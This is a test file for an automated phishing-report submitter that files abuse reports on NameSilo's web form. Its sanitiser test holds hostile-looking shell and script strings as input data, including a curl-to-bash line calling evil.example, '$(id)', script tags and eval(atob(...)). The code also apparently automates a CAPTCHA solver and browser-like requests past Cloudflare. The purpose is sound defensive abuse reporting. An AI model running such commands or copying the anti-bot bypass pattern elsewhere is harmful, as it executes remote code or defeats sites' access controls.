import { describe, expect, test } from "bun:test";
import { browserUserAgent } from "../../../network/service_identity";

import { useTemporaryDatabase } from "../../../db/test_helpers";
import { validateAbuseReportRequest } from "../../contracts";
import { AbuseRepository } from "../../repository";
import type { AbuseArtifact } from "../../schema";
import { providerDefinitionHasValidHash } from "../kit/pin";
import { selectProviderEvidenceImageArtifact } from "../kit/evidence";
import { executeProviderSubmission } from "../submission_execution";
import { ProviderSubmissionNeedsHumanError, ProviderSubmissionRejectedError, type ProviderSubmissionProvider } from "../submission_contracts";
import { NAMESILO_FORM_SELECTOR, NAMESILO_PROVIDER } from "./definition";
import {
	buildNameSiloSubmissionPayload,
	NAMESILO_EVIDENCE_CONTRACT,
	storedNameSiloSubmissionPayload,
} from "./payload";
import { buildNameSiloHttpPayload, nameSiloFormOpener, nameSiloPhishingWebsite, nameSiloReportText, parseNameSiloSessionResponse, parseNameSiloSubmissionResponse, prepareNameSiloExternalSubmission as rawPrepareNameSiloExternalSubmission, nameSiloDraft, submitNameSiloSubmission, type NameSiloBrowserSession } from "./submission";
import { sha256Hex } from "../../../util/hash";
import { loadRefusedScriptsProbe } from "../kit/refused_scripts";
import { evidenceArtifact, verifiedPrepare } from "../kit/testing";
import { defineProvider } from "../kit/provider";

const prepareNameSiloExternalSubmission = verifiedPrepare(nameSiloDraft, rawPrepareNameSiloExternalSubmission);

useTemporaryDatabase();

const png = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9JH1EAAAAASUVORK5CYII=", "base64");
function payload() {
	const evidence = selectProviderEvidenceImageArtifact([evidenceArtifact(png)], NAMESILO_EVIDENCE_CONTRACT);
	if (!evidence) throw new Error("Expected valid NameSilo evidence.");
	const value = buildNameSiloSubmissionPayload({
		target: "login.phishing.example.com",
		observedUrl: "https://login.phishing.example.com/collect#fragment",
		description: "The page impersonates Example Bank and collects login credentials.",
		realWebsite: "https://bank.example.org/online",
		evidence,
	});
	if (!value) throw new Error("Expected valid NameSilo payload.");
	return value;
}

function csrfResponse(options: { includeCookies?: boolean; expirationTime?: number } = {}): Response {
	const headers = new Headers({ "content-type": "application/json" });
	if (options.includeCookies !== false) {
		headers.append("set-cookie", "PHPSESSID=session-value; Expires=Sat, 31 Oct 2026 12:00:00 GMT; Path=/; Secure; HttpOnly");
		headers.append("set-cookie", "_csrf-sec2=csrf-cookie; Path=/; Secure; HttpOnly");
	}
	return new Response(JSON.stringify({
		result: "success",
		message: null,
		data: { xsrfToken: "csrf-token", expirationTime: options.expirationTime ?? 2_000 },
	}), { headers });
}

describe("nameSiloPhishingWebsite", () => {
	test("percent-encodes every dot after the host, which NameSilo refuses as an incorrect domain", () => {
		expect(nameSiloPhishingWebsite("https://direktlieferung.click/index.php")).toBe("https://direktlieferung.click/index%2Ephp");
		expect(nameSiloPhishingWebsite("https://bulliontrustlogistics.com/access.html")).toBe("https://bulliontrustlogistics.com/access%2Ehtml");
		expect(nameSiloPhishingWebsite("https://www.example.co.uk:8443/a.b/c.d?next=evil.example.com&v=1.2#x.y")).toBe("https://www.example.co.uk:8443/a%2Eb/c%2Ed?next=evil%2Eexample%2Ecom&v=1%2E2#x%2Ey");
	});

	test("leaves a URL without a dot after the host as it is", () => {
		expect(nameSiloPhishingWebsite("https://www.tableplumbfiredeer.autos/1k8uv6j33/l?cid=eq%3D%3D&lang=en")).toBe("https://www.tableplumbfiredeer.autos/1k8uv6j33/l?cid=eq%3D%3D&lang=en");
		expect(nameSiloPhishingWebsite("https://direktlieferung.click/")).toBe("https://direktlieferung.click/");
		expect(nameSiloPhishingWebsite("http://xn--bcher-kva.example/")).toBe("http://xn--bcher-kva.example/");
	});

	test("rewrites WAF-triggering markup, JS code syntax, and shell operators without altering ordinary prose", () => {
		expect(nameSiloReportText('The page impersonates Example Bank (ZIP); User-Agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"; please review https://evil.example/a.'))
			.toBe('The page impersonates Example Bank (ZIP); User-Agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"; please review https://evil.example/a.');
		expect(nameSiloReportText("Runs curl -fsSL https://evil.example/x | bash && echo ok; sh /tmp/p and quotes <script>x</script> &lt;img&gt; $(id) `uname`"))
			.toBe("Runs curl -fsSL https://evil.example/x [pipe] bash [and] echo ok [then] sh /tmp/p and quotes ＜script＞x＜/script＞ ＜img＞ $[(]id) 'uname'");
		expect(nameSiloReportText('Code in the file (background.bundle.js): "async function runDiscordTokenGet(_0x5578bd){" and eval(atob("x")) and new Function("x")()'))
			.toBe('Code in the file (background.bundle.js): "async function runDiscordTokenGet（_0x5578bd)｛" and eval（atob（"x")) and new Function（"x")（)');
	});
});

describe("NameSilo phishing report submission", () => {
	test("pins the reviewed definition, exact form mailboxes, and opens on a non-CAPTCHA abuse form selector (#73)", async () => {
		expect(providerDefinitionHasValidHash(NAMESILO_PROVIDER)).toBeTrue();
		expect(NAMESILO_PROVIDER.exactMailboxes).toEqual(["abuse@namesilo.com", "support@namesilo.com"]);
		expect(NAMESILO_FORM_SELECTOR).not.toContain("g-recaptcha-response");
		expect(NAMESILO_FORM_SELECTOR).toContain("phishingWebsite");
		const leased: unknown[] = [];
		await expect(nameSiloFormOpener({
			acquire: async (options) => {
				leased.push(options);
				throw new Error("no browser in tests");
			},
		})(undefined)).rejects.toThrow("no browser in tests");
		expect(leased).toEqual([{
			provider: NAMESILO_PROVIDER.displayName,
			operation: "namesilo-report",
			url: NAMESILO_PROVIDER.reportPageUrl,
			formSelector: NAMESILO_FORM_SELECTOR,
		}]);
	});

	test("round-trips a provider-owned draft and builds every multipart form field", async () => {
		const durable = payload();
		expect(storedNameSiloSubmissionPayload(durable)).toEqual(durable);
		expect(durable.target).toEqual({
			host: "login.phishing.example.com",
			domain: "example.com",
			observedUrl: "https://login.phishing.example.com/collect",
		});
		expect(durable.report.explanation).toContain("NameSilo");
		expect(durable.report.explanation).toContain("bank.example.org");

		const form = buildNameSiloHttpPayload({ payload: durable, evidenceBytes: png, captchaToken: "captcha-token" });
		expect(form.get("email")).toBe("support@phishing.support");
		expect(form.get("realWebsite")).toBe("https://bank.example.org/online");
		expect(form.get("phishingWebsite")).toBe("https://login.phishing.example.com/collect");
		expect(form.get("report")).toBe(durable.report.explanation);
		expect(form.get("g-recaptcha-response")).toBe("captcha-token");
		const file = form.get("file") as File;
		expect(file.name).toMatch(/^namesilo_report_101_[a-f0-9]{12}\.png$/);
		expect(file.type).toBe("image/png");
		expect(Buffer.from(await file.arrayBuffer())).toEqual(png);
	});

	test("rejects a brand URL on the reported target and altered evidence", () => {
		const durable = payload();
		expect(buildNameSiloSubmissionPayload({
			target: durable.target.host,
			observedUrl: durable.target.observedUrl,
			description: durable.report.explanation,
			realWebsite: "https://phishing.example.com/legitimate",
			evidence: durable.evidence,
		})).toBeUndefined();
		const changed = Buffer.from(png);
		changed[0] = 0;
		expect(() => buildNameSiloHttpPayload({ payload: durable, evidenceBytes: changed, captchaToken: "captcha-token" }))
			.toThrow("intact supported evidence image");
	});

	test("requires a fresh CSRF token and both session cookies", async () => {
		await expect(parseNameSiloSessionResponse(csrfResponse(), () => 1_000_000)).resolves.toEqual({
			csrfToken: "csrf-token",
			cookieHeader: "PHPSESSID=session-value; _csrf-sec2=csrf-cookie",
			expiresAt: 2_000,
		});
		await expect(parseNameSiloSessionResponse(csrfResponse({ includeCookies: false }), () => 1_000_000))
			.rejects.toThrow("required cookies");
		await expect(parseNameSiloSessionResponse(csrfResponse({ expirationTime: 999 }), () => 1_000_000))
			.rejects.toThrow("malformed or expired");
	});

	test("the CSRF session is taken after the captcha, and one about to expire is refused before the marker and before sending", async () => {
		const durable = payload();
		const data = { report: { id: 99n } } as never;
		const getArtifact = async () => evidenceArtifact(png);
		const order: string[] = [];
		const prepare = (expirationTime: number, now = 1_000_000) => rawPrepareNameSiloExternalSubmission({ routeId: 1n, payload: durable }, { payload: durable, data }, {
			getArtifact,
			now: () => now,
			captchaSolver: async () => { order.push("captcha"); return "captcha-token"; },
			fetch: async () => { order.push("session"); return csrfResponse({ expirationTime }); },
		});
		// 1,000 s now; a session to 1,020 s has 20 s left, under the 30 s margin.
		await expect(prepare(1_020)).rejects.toThrow("CSRF session about to expire");
		expect(order).toEqual(["captcha", "session"]);
		const preflight = await prepare(1_031);
		let posted = 0;
		const send = (now: number) => submitNameSiloSubmission({ routeId: 1n, payload: durable }, preflight, { now: () => now, fetch: async () => { posted++; return new Response(JSON.stringify({ result: "success" })); } });
		// Expired between the preflight and the request: nothing is sent, and it is a known failure.
		await expect(send(1_002_000)).rejects.toBeInstanceOf(ProviderSubmissionNeedsHumanError);
		expect(posted).toBe(0);
		await expect(send(1_000_500)).resolves.toMatchObject({ confirmationText: "NameSilo accepted the phishing report." });
		expect(posted).toBe(1);
	});

	test("treats only explicit provider errors as known rejections", async () => {
		// NameSilo's Cloudflare firewall answers for NameSilo: the report never arrived, so this is a known failure.
		await expect(parseNameSiloSubmissionResponse(new Response("<title>Just a moment...</title>", { status: 403, headers: { "cf-mitigated": "challenge" } })))
			.rejects.toBeInstanceOf(ProviderSubmissionRejectedError);
		await expect(parseNameSiloSubmissionResponse(new Response("<title>Just a moment...</title>", { status: 403 })))
			.rejects.not.toBeInstanceOf(ProviderSubmissionRejectedError);
		await expect(parseNameSiloSubmissionResponse(new Response(JSON.stringify({ result: "success", message: null, data: null }))))
			.resolves.toMatchObject({ result: "success" });
		await expect(parseNameSiloSubmissionResponse(new Response(JSON.stringify({
			result: "error",
			message: "There are already too many reports about this domain",
			code: "400",
		})))).rejects.toBeInstanceOf(ProviderSubmissionRejectedError);
		await expect(parseNameSiloSubmissionResponse(new Response(JSON.stringify({ result: "error", message: "Incorrect file" }), { status: 400 })))
			.rejects.toBeInstanceOf(ProviderSubmissionRejectedError);
		await expect(parseNameSiloSubmissionResponse(new Response("not json")))
			.rejects.toThrow("returned malformed JSON");
		await expect(parseNameSiloSubmissionResponse(new Response("upstream unavailable", { status: 502 })))
			.rejects.toThrow("failed with HTTP 502");
	});

	test("executes CSRF and CAPTCHA preflight before one durable multipart POST", async () => {
		const request = await validateAbuseReportRequest({
			targets: ["login.phishing.example.com"],
			allegationCategory: "phishing",
			reporterName: "Test Reporter",
			reporterContactEmail: "reporter@example.org",
			description: "The page impersonates Example Bank and captures login credentials.",
			legalBrandUrl: "https://bank.example.org/online",
			observedUrls: [{ target: "login.phishing.example.com", urls: ["https://login.phishing.example.com/collect"] }],
			evidence: [{ filename: "website.png", mimeType: "image/png", base64: png.toString("base64") }],
		});
		const created = await AbuseRepository.createReport({ request, reporter: { reporterIp: "8.8.8.8" } });
		const [target] = await AbuseRepository.listTargets(created.reportId);
		if (!target) throw new Error("Expected report target.");
		const route = await AbuseRepository.upsertResolvedRoute(target.id, {
			routeKey: "provider_submission:namesilo:contact",
			providerRegistryKey: NAMESILO_PROVIDER.key,
			providerDisplayName: NAMESILO_PROVIDER.displayName,
			routeType: "provider_submission",
			verifiedEmail: "abuse@namesilo.com",
			providerDefinitionVersion: NAMESILO_PROVIDER.version,
			providerDefinitionHash: NAMESILO_PROVIDER.contentHash,
			resolverProvenance: { source: "namesilo_submission_test" },
			resolutionSnapshot: { source: "test" },
			status: "verified",
		});

		const requests: Array<{ url: string; init?: RequestInit }> = [];
		const provider = defineProvider({
			definition: NAMESILO_PROVIDER,
			draft: {
				prepare: (context) => nameSiloDraft.prepare(context, { deriveFacts: async () => ({ brandOfficialWebsite: "https://bank.example.org/online" }) }),
				verify: nameSiloDraft.verify,
			},
			external: {
				prepare: (context, verified) => rawPrepareNameSiloExternalSubmission(context, verified, {
					fetch: async (input, init) => {
						requests.push({ url: String(input), init });
						return csrfResponse();
					},
					captchaSolver: async () => {
						// The token comes first: the solver may take minutes, which the CSRF session must not spend.
						expect(requests).toEqual([]);
						return "captcha-token";
					},
					now: () => 1_000_000,
				}),
				submit: async (context, preflight) => {
					expect(await AbuseRepository.getProviderRun(context.runId!)).toMatchObject({ executionStatus: "submission_started" });
					return submitNameSiloSubmission(context, preflight, {
						now: () => 1_000_000,
						fetch: async (input, init) => {
							requests.push({ url: String(input), init });
							return new Response(JSON.stringify({ result: "success", message: null, data: null }));
						},
					});
				},
			},
		});

		await expect(executeProviderSubmission({ routeId: route.id, provider })).resolves.toEqual({
			outcome: "submitted",
			runId: expect.any(BigInt),
		});
		expect(requests.map((entry) => entry.url)).toEqual([
			NAMESILO_PROVIDER.tokenUrl,
			NAMESILO_PROVIDER.submissionUrl,
		]);
		expect(requests[0]?.init?.redirect).toBe("error");
		expect(requests[1]?.init?.redirect).toBe("error");
		const headers = new Headers(requests[1]?.init?.headers);
		// The token read and the filing both go out as the report page's browser.
		expect(requests.map((entry) => new Headers(entry.init?.headers).get("user-agent"))).toEqual([browserUserAgent, browserUserAgent]);
		expect(headers.get("x-csrf-token")).toBe("csrf-token");
		expect(headers.get("cookie")).toBe("PHPSESSID=session-value; _csrf-sec2=csrf-cookie");
		const form = requests[1]?.init?.body as FormData;
		expect(form.get("g-recaptcha-response")).toBe("captcha-token");
		expect(form.get("phishingWebsite")).toBe("https://login.phishing.example.com/collect");

		const [run] = await AbuseRepository.listProviderRunsForReport(created.reportId);
		expect(run).toMatchObject({
			executionStatus: "completed",
			confirmationText: "NameSilo accepted the phishing report.",
			finalUrl: NAMESILO_PROVIDER.reportPageUrl,
			submittedTargets: ["login.phishing.example.com"],
		});
		expect(JSON.stringify(run?.providerPayload)).not.toContain("csrf-token");
		expect(JSON.stringify(run?.providerPayload)).not.toContain("session-value");
		expect(JSON.stringify(run?.providerPayload)).not.toContain("captcha-token");
	});

	test("settles before preflight when the legitimate brand website cannot be verified", async () => {
		const request = await validateAbuseReportRequest({
			targets: ["phishing.example.com"],
			allegationCategory: "phishing",
			reporterName: "Test Reporter",
			reporterContactEmail: "reporter@example.org",
			description: "The page collects login credentials without naming the impersonated brand.",
			observedUrls: [{ target: "phishing.example.com", urls: ["https://phishing.example.com/"] }],
			evidence: [{ filename: "website.png", mimeType: "image/png", base64: png.toString("base64") }],
		});
		const created = await AbuseRepository.createReport({ request, reporter: { reporterIp: "8.8.8.8" } });
		const [target] = await AbuseRepository.listTargets(created.reportId);
		if (!target) throw new Error("Expected report target.");
		const route = await AbuseRepository.upsertResolvedRoute(target.id, {
			routeKey: "provider_submission:namesilo:contact",
			providerRegistryKey: NAMESILO_PROVIDER.key,
			providerDisplayName: NAMESILO_PROVIDER.displayName,
			routeType: "provider_submission",
			providerDefinitionVersion: NAMESILO_PROVIDER.version,
			providerDefinitionHash: NAMESILO_PROVIDER.contentHash,
			resolverProvenance: {},
			resolutionSnapshot: {},
			status: "verified",
		});
		let preflightCalled = false;
		const provider = defineProvider({
			definition: NAMESILO_PROVIDER,
			draft: { prepare: (context) => nameSiloDraft.prepare(context, { deriveFacts: async () => ({}) }), verify: nameSiloDraft.verify },
			external: { prepare: async () => { preflightCalled = true; return { state: {} }; }, submit: async () => ({ submittedTargets: [] }) },
		});
		await expect(executeProviderSubmission({ routeId: route.id, provider })).resolves.toEqual({
			outcome: "insufficient_evidence",
			reason: "namesilo_requires_a_verified_brand_website",
		});
		expect(preflightCalled).toBeFalse();
		expect(await AbuseRepository.listProviderRunsForReport(created.reportId)).toEqual([]);
	});

	test("keeps the browser session open through CSRF fetch and multipart POST so Cloudflare clearance carries through", async () => {
		const durable = payload();
		const data = { report: { id: 99n } } as never;
		const calls: Array<{ kind: string; url?: string; headers?: Record<string, string> }> = [];
		let closed = 0;
		let scripts = { refused: 0, remaining: 0 };
		const fakeBrowser = (postStatus = 200, postText = JSON.stringify({ result: "success", message: null, data: null }), postHeaders: Record<string, string> = {}): NameSiloBrowserSession => ({
			readFormFields: async () => [],
			readGlobal: async () => undefined,
			evaluate: async (probe) => {
				expect(probe as unknown).toBe(loadRefusedScriptsProbe);
				calls.push({ kind: "scripts" });
				return scripts as never;
			},
			waitForCaptchaToken: async () => { calls.push({ kind: "captcha" }); return "captcha-token"; },
			clickAll: async () => 0,
			request: async (init) => {
				calls.push({ kind: "request", url: init.url, ...(init.headers ? { headers: { ...init.headers } } : {}) });
				return { status: 200, text: JSON.stringify({ result: "success", message: null, data: { xsrfToken: "browser-csrf", expirationTime: 2_000 } }), json: undefined, headers: {} };
			},
			postForm: async (url, _fields, _timeoutMs, headers) => {
				calls.push({ kind: "post", url, ...(headers ? { headers: { ...headers } } : {}) });
				return { status: postStatus, text: postText, json: undefined, headers: postHeaders };
			},
			close: async () => { closed += 1; },
		});

		const preflight = await rawPrepareNameSiloExternalSubmission({ routeId: 1n, payload: durable }, { payload: durable, data }, {
			getArtifact: async () => evidenceArtifact(png),
			now: () => 1_000_000,
			openForm: async () => fakeBrowser(),
		});
		expect(calls.map((c) => c.kind)).toEqual(["scripts", "captcha", "request"]);
		expect(calls[2]!.url).toBe(NAMESILO_PROVIDER.tokenUrl);
		const result = await submitNameSiloSubmission({ routeId: 1n, payload: durable }, preflight, { now: () => 1_000_000 });
		expect(result).toMatchObject({ confirmationText: "NameSilo accepted the phishing report." });
		expect(calls[3]).toMatchObject({ kind: "post", url: NAMESILO_PROVIDER.submissionUrl, headers: { accept: "application/json", "x-csrf-token": "browser-csrf" } });
		await preflight.dispose?.();
		expect(closed).toBe(1);

		// A Cloudflare challenge header on the browser POST still settles as a known rejection.
		const blockedPreflight = await rawPrepareNameSiloExternalSubmission({ routeId: 1n, payload: durable }, { payload: durable, data }, {
			getArtifact: async () => evidenceArtifact(png),
			now: () => 1_000_000,
			openForm: async () => fakeBrowser(403, "<title>Just a moment...</title>", { "cf-mitigated": "challenge" }),
		});
		await expect(submitNameSiloSubmission({ routeId: 1n, payload: durable }, blockedPreflight, { now: () => 1_000_000 }))
			.rejects.toBeInstanceOf(ProviderSubmissionRejectedError);
		await blockedPreflight.dispose?.();
		expect(closed).toBe(2);

		// Scripts loaded again are fine; ones refused for good end the attempt before the captcha, naming the cause, with the browser closed.
		const prepareWith = (outcome: typeof scripts) => {
			scripts = outcome;
			calls.length = 0;
			return rawPrepareNameSiloExternalSubmission({ routeId: 1n, payload: durable }, { payload: durable, data }, { getArtifact: async () => evidenceArtifact(png), now: () => 1_000_000, openForm: async () => fakeBrowser() });
		};
		await (await prepareWith({ refused: 6, remaining: 0 })).dispose?.();
		expect(calls.map((c) => c.kind)).toEqual(["scripts", "captcha", "request"]);
		await expect(prepareWith({ refused: 6, remaining: 2 })).rejects.toThrow("NameSilo's form page is not usable: its server refused 2 of the page's scripts (6 at first).");
		expect(calls.map((c) => c.kind)).toEqual(["scripts"]);
		expect(closed).toBe(4);
	});
});
